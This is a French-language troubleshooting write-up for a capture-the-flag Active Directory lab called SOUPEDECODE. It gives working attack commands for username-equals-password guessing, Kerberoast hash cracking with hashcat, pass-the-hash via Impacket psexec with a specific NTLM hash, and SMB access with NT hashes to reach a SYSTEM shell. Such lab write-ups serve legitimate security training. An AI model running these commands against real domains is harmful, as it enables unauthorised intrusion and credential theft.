# Erreurs et Solutions - CTF SOUPEDECODE

## 🚨 PROBLÈMES MAJEURS RENCONTRÉS

### 1. ❌ Metasploit RID Cycling Bloqué
**Erreur rencontrée:**
```
[-] STATUS_ACCESS_DENIED when using auxiliary/scanner/smb/smb_lookupsid
```

**Cause:** CTF configuré pour bloquer les tentatives RID cycling classiques

**Solution appliquée:**
```bash
# Alternative: Test username=password manuel
smbclient -L //<TARGET_IP> -U 'ybob317%ybob317'
# ✅ Succès: ybob317:ybob317 fonctionne
```

**Leçon:** Toujours avoir une méthode alternative pour la découverte d'utilisateurs

---

### 2. ❌ Désynchronisation Kerberos
**Erreur rencontrée:**
```
Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

**Cause:** Horloge locale décalée vs serveur AD

**Solution appliquée:**
```bash
# Configuration DNS obligatoire
echo "<TARGET_IP> soupedecode.local" >> /etc/hosts

# Synchronisation temps critique
sudo apt install ntpdate sntp -y
sudo sntp -sS soupedecode.local
```

**Leçon:** TOUJOURS synchroniser l'heure avant les attaques Kerberos

---

### 3. ❌ Format de Hash Non Reconnu
**Erreur rencontrée:**
```
john: Unknown hash type in tickets.txt
```

**Cause:** John the Ripper ne reconnaît pas le format Kerberos TGS par défaut

**Solution appliquée:**
```bash
# Utiliser hashcat avec le bon mode
hashcat -m 13100 tickets.txt rockyou.txt --force

# Mode 13100 = Kerberos 5 TGS-REP etype 23
```

**Leçon:** hashcat souvent plus flexible que john pour les formats spécialisés

---

### 4. ❌ Pass-the-Hash avec Mauvais Hash
**Erreur rencontrée:**
```
[-] SMB SessionError: STATUS_LOGON_FAILURE
```

**Cause:** Tentative avec hash utilisateur au lieu de hash machine administrateur

**Solution appliquée:**
```bash
# Test systématique de tous les hashes machine du backup
python3 psexec.py -hashes aad3b435b51404eeaad3b435b51404ee:e41da7e79a4c76dbd9cf79d1cb325559 SOUPEDECODE.LOCAL/FileServer$@<TARGET_IP>
# ✅ FileServer$ hash fonctionne pour shell SYSTEM
```

**Leçon:** Les comptes machine peuvent avoir privilèges administrateur

---

### 5. ❌ Syntaxe SMB avec Hash NTLM
**Erreur rencontrée:**
```
NT_STATUS_LOGON_FAILURE with incorrect hash format
```

**Cause:** Mauvaise syntaxe pour l'authentification par hash

**Solution appliquée:**
```bash
# Format correct pour smbclient avec hash
smbclient //<TARGET_IP>/C$ -U 'SOUPEDECODE.LOCAL/FileServer$' --pw-nt-hash e41da7e79a4c76dbd9cf79d1cb325559
```

**Leçon:** Attention à la syntaxe exacte: --pw-nt-hash + domaine\utilisateur$

---

## 🔧 SOLUTIONS ALTERNATIVES TESTÉES

### Alternative 1: Evil-WinRM
```bash
evil-winrm -i <TARGET_IP> -u file_svc -p 'Password123!!'
# Résultat: rpc_s_access_denied
```
**Verdict:** Échoue, compte sans privilèges WinRM

### Alternative 2: WMIExec
```bash
python3 wmiexec.py SOUPEDECODE.LOCAL/file_svc:'Password123!!'@<TARGET_IP>
# Résultat: rpc_s_access_denied
```
**Verdict:** Échoue, mêmes restrictions que PSExec

### Alternative 3: SMBExec
```bash
python3 smbexec.py SOUPEDECODE.LOCAL/file_svc:'Password123!!'@<TARGET_IP>
# Résultat: DCERPC Runtime Error: code: 0x5
```
**Verdict:** Échoue, privilèges insuffisants

### Alternative 4: Secretsdump Direct
```bash
python3 secretsdump.py SOUPEDECODE.LOCAL/file_svc:'Password123!!'@<TARGET_IP>
# Résultat: DRSR SessionError: ERROR_DS_DRA_BAD_DN
```
**Verdict:** Échoue, pas de privilèges DCSync

---

## 📋 CHECKLIST DEBUG

### Avant GetUserSPNs:
- [ ] DNS configuré dans /etc/hosts
- [ ] Synchronisation temps réussie
- [ ] Credentials valides testés
- [ ] Connectivité port 88 (Kerberos)

### Avant Crackage:
- [ ] Hashes extraits sans erreur
- [ ] Format de hash identifié
- [ ] Wordlist disponible (rockyou.txt)
- [ ] Hashcat/John fonctionnel

### Avant Pass-the-Hash:
- [ ] Hash NTLM correct (32 caractères hex)
- [ ] Format LM:NTLM respecté
- [ ] Compte avec privilèges suffisants
- [ ] Syntaxe domaine\utilisateur$ correcte

### Vérification Shell:
- [ ] Commande whoami fonctionne
- [ ] Répertoire Administrator accessible
- [ ] Fichier root.txt présent et lisible
- [ ] Téléchargement/copie possible

---

## ⚡ COMMANDES DE RÉCUPÉRATION

### Redémarrer sync Kerberos:
```bash
sudo sntp -sS soupedecode.local
sudo systemctl restart systemd-timesyncd
```

### Test rapide SMB:
```bash
smbclient -L //<TARGET_IP> -U 'guest%'
```

### Vérification hash format:
```bash
echo "hash" | wc -c  # Doit être 33 (32 + newline)
```

### Test PSExec sans hash:
```bash
python3 psexec.py SOUPEDECODE.LOCAL/utilisateur:motdepasse@<TARGET_IP>
```

---

## 📊 TEMPS DE RÉSOLUTION

| Problème | Temps Debug | Solution |
|----------|-------------|----------|
| RID Cycling bloqué | 30 min | Alternative username=password |
| Sync Kerberos | 10 min | sntp -sS + /etc/hosts |
| Format hash | 15 min | Hashcat mode 13100 |
| Pass-the-Hash | 45 min | Test tous hashes machine |
| Syntaxe SMB | 5 min | Documentation --pw-nt-hash |

**Total temps debug:** ~105 minutes  
**Temps résolution directe:** ~45 minutes avec ce guide

---

## 🎯 POINTS CRITIQUES

1. **Synchronisation obligatoire** - Kerberos ne fonctionne jamais sans sync temps
2. **Tests alternatifs** - Si méthode A échoue, essayer méthode B immédiatement  
3. **Format précis** - Attention aux syntaxes exactes pour hashes et domaines
4. **Patience** - Certains hash prennent du temps, ne pas abandonner trop vite
5. **Documentation** - Noter chaque erreur pour éviter répétition

---

*Guide créé après résolution complète avec toutes erreurs documentées*
